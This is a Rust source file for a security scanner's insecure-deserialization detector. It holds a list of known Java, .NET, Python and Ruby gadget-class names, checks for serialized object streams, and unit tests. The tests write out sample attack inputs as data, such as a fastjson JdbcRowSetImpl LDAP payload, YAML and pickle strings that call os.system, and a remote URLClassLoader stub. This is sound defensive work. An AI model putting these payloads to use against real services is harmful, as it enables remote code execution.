//! Insecure deserialization: serialized object streams and the type hints
//! that make a deserializer build attacker-chosen classes.

use std::sync::LazyLock;

use super::util::{PhraseSet, find, hit};
use crate::{Category, Hit, Kind, Severity, ValueDetector};

pub struct Deserialization;

/// Class and marker names that only appear in gadget chains or in the
/// formats that carry them.
static GADGETS: LazyLock<PhraseSet> = LazyLock::new(|| {
    PhraseSet::new(&[
        "org.apache.commons.collections", "invokertransformer", "chainedtransformer", "constanttransformer",
        "instantiatetransformer", "templatesimpl", "jdbcrowsetimpl", "com.sun.rowset", "badattributevalueexpexception",
        "com.sun.org.apache.xalan", "com.sun.org.apache.bcel", "bsh.interpreter", "ysoserial",
        "org.codehaus.groovy.runtime", "com.mchange.v2.c3p0", "sun.rmi.server.unicastref", "java.beans.xmldecoder",
        "java.beans.eventhandler", "javax.management.badattributevalueexpexception", "org.springframework.beans.factory.objectfactory",
        "com.sun.jndi", "javax.naming.reference", "org.apache.xbean", "org.apache.shiro", "com.alibaba.fastjson",
        "org.apache.ibatis.datasource", "com.zaxxer.hikari", "ch.qos.logback.core.db", "org.hibernate.jmx",
        "objectdataprovider", "typeconfusedelegate", "system.windows.data", "system.diagnostics.process",
        "system.configuration.install", "windowsidentity", "system.web.ui.losformatter", "!!python/object",
        "!!python/name", "!!python/module", "!ruby/object", "!ruby/hash", "!!javax.script", "!!java.", "!!com.sun",
        "!!org.springframework", "<serializable xmlns", "java.lang.processbuilder", "java.lang.runtime",
        "xstream", "sun.reflect.annotation.annotationinvocationhandler", "java.util.priorityqueue",
        "org.apache.wicket", "javax.swing.uidefaults", "com.sun.xml.internal", "marshalledobject",
    ])
});

static PICKLE: LazyLock<PhraseSet> = LazyLock::new(|| {
    PhraseSet::new(&["cos\nsystem", "cposix\nsystem", "csubprocess\n", "c__builtin__\n", "cbuiltins\n", "cnt\nsystem", "c__main__\n"])
});

/// `O:8:"stdClass":1:{` or `C:11:"ArrayObject":…` at `at`.
fn php_object_at(s: &[u8], at: usize) -> bool {
    let rest = &s[at + 2..];
    let digits = rest.iter().take_while(|b| b.is_ascii_digit()).count();
    if digits == 0 || digits > 4 || rest.get(digits) != Some(&b':') || rest.get(digits + 1) != Some(&b'"') {
        return false;
    }
    let name = &rest[digits + 2..];
    let len = name.iter().take(120).take_while(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'\\')).count();
    len > 0 && name.get(len) == Some(&b'"') && name.get(len + 1) == Some(&b':') && name.get(len + 2).is_some_and(u8::is_ascii_digit)
}

fn php_object(s: &[u8]) -> bool {
    let mut i = 0;
    while i + 6 < s.len() {
        if matches!(s[i], b'O' | b'C') && s[i + 1] == b':' && (i == 0 || !s[i - 1].is_ascii_alphanumeric()) && php_object_at(s, i) {
            return true;
        }
        i += 1;
    }
    false
}

/// A serialized PHP array or scalar: `a:2:{s:3:"key";…}`.
fn php_array(s: &[u8]) -> bool {
    let t = s.trim_ascii();
    t.len() > 8 && t.starts_with(b"a:") && t[2..].iter().take(5).any(|&b| b == b'{') && t.ends_with(b"}") && (find(t, b";s:").is_some() || find(t, b"{s:").is_some() || find(t, b"{i:").is_some())
}

/// A dotted class name such as `com.example.Foo` or `org.x.y.Bar$Baz`.
fn looks_like_class(v: &[u8]) -> bool {
    let v = v.trim_ascii();
    let v = v.strip_prefix(b"L").filter(|r| r.ends_with(b";")).unwrap_or(v);
    let dots = v.iter().filter(|&&b| b == b'.').count();
    dots >= 2
        && v.len() <= 200
        && v.iter().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'$' | b';'))
        && [&b"com."[..], b"org.", b"java.", b"javax.", b"sun.", b"net.", b"oracle.", b"io.", b"ch.", b"jdk."].iter().any(|p| v.starts_with(p))
}

impl ValueDetector for Deserialization {
    fn name(&self) -> &'static str {
        "deserialization"
    }

    fn applies(&self, kind: Kind) -> bool {
        kind.is_parameter() || matches!(kind, Kind::BodyRaw | Kind::JsonKey | Kind::Header | Kind::FileContent | Kind::Path)
    }

    fn detect(&self, bytes: &[u8], kind: Kind) -> Option<Hit> {
        if bytes.len() < 5 {
            return None;
        }
        let cat = Category::Deserialization;
        let t = bytes.trim_ascii();
        if kind == Kind::JsonKey {
            // Polymorphic type hints: fastjson `@type`, Jackson `@class`,
            // Json.NET `$type`.
            return matches!(t, b"@type" | b"@class" | b"$type").then(|| Hit {
                category: cat,
                severity: Severity::High,
                message: format!("JSON type hint key {}", String::from_utf8_lossy(t)),
            });
        }
        // Java object streams: raw, base64 and hex.
        if t.starts_with(&[0xac, 0xed, 0x00, 0x05]) || t.starts_with(b"rO0AB") && t.len() >= 16 || t.len() >= 16 && t[..8].eq_ignore_ascii_case(b"aced0005") {
            return hit(cat, Severity::Critical, "serialized Java object stream");
        }
        if t.starts_with(b"AAEAAAD/////") {
            return hit(cat, Severity::Critical, "serialized .NET BinaryFormatter stream");
        }
        let head = &bytes[..bytes.len().min(128 * 1024)];
        if let Some(found) = GADGETS.first(head) {
            // In free text these are documentation; they count next to the
            // syntax of a format that instantiates them.
            let structured = head.iter().any(|b| matches!(b, b'<' | b'{' | b'!' | b'"' | 0..=8));
            // `java.lang.RuntimeException` in a log line is not a gadget.
            let runtime_only = found == "java.lang.runtime" && find(&head.to_ascii_lowercase(), b"java.lang.runtimeexception").is_some();
            if structured && !runtime_only && kind != Kind::Header {
                return hit(cat, Severity::Critical, format!("deserialization gadget or object tag ({found})"));
            }
        }
        if kind == Kind::Header || kind == Kind::Path && !t.contains(&b':') {
            return None;
        }
        if php_object(head) {
            return hit(cat, Severity::Critical, "serialized PHP object");
        }
        if PICKLE.any(head) {
            return hit(cat, Severity::Critical, "Python pickle that imports a callable");
        }
        if kind == Kind::BodyRaw || kind == Kind::FileContent {
            return None;
        }
        if php_array(t) {
            return hit(cat, Severity::Medium, "serialized PHP array");
        }
        if kind == Kind::JsonValue && looks_like_class(t) {
            return hit(cat, Severity::Low, "JSON value naming a Java class");
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(v: &[u8], kind: Kind) -> u32 {
        Deserialization.detect(v, kind).map_or(0, |h| h.severity.score())
    }

    #[test]
    fn attacks() {
        for v in [
            &b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAK"[..],
            b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap",
            b"aced00057372001168",
            b"AAEAAAD/////AQAAAAAAAAAMAgAAAF",
            b"O:12:\"vB_dB_Result\":2:{s:5:\"\0*\0db\";O:11:\"vB_Database\":0:{}}",
            b"a:1:{i:0;O:8:\"stdClass\":0:{}}",
            b"<java version=\"1.8\" class=\"java.beans.XMLDecoder\"><object class=\"java.lang.ProcessBuilder\">",
            b"{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://x/a\"}",
            b"!!python/object/apply:os.system ['id']",
            b"--- !ruby/object:Gem::Installer\ni: x",
            b"!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://x/\"]]]]",
            b"cos\nsystem\n(S'id'\ntR.",
            b"<methodCall><params><param><value><serializable xmlns=\"http://ws.apache.org/xmlrpc/namespaces/extensions\">",
        ] {
            assert_eq!(score(v, Kind::FormValue), 5, "{}", String::from_utf8_lossy(v));
        }
        assert_eq!(score(b"@type", Kind::JsonKey), 4);
        assert_eq!(score(b"com.example.payments.Card", Kind::JsonValue), 2);
    }

    #[test]
    fn benign() {
        for v in [
            &b"java.lang.RuntimeException: boom at Foo.bar(Foo.java:1) {id=1}"[..],
            b"O: 12 items",
            b"C:\\Users\\me",
            b"ratio O:2 C:3",
            b"hello world",
            b"rO0",
            b"/wEPDwUKLTYxNzM1NjQ5Mw9kFgICAw9kFgQCAQ8PFgIeBFRleHQFB1dlbGNvbWVkZAID",
            b"we use xstream for xml",
            b"s:5:hello",
        ] {
            assert_eq!(score(v, Kind::FormValue), 0, "{}", String::from_utf8_lossy(v));
        }
        assert_eq!(score(b"a:2:{s:1:\"a\";i:1;s:1:\"b\";i:2;}", Kind::CookieValue), 3);
    }
}
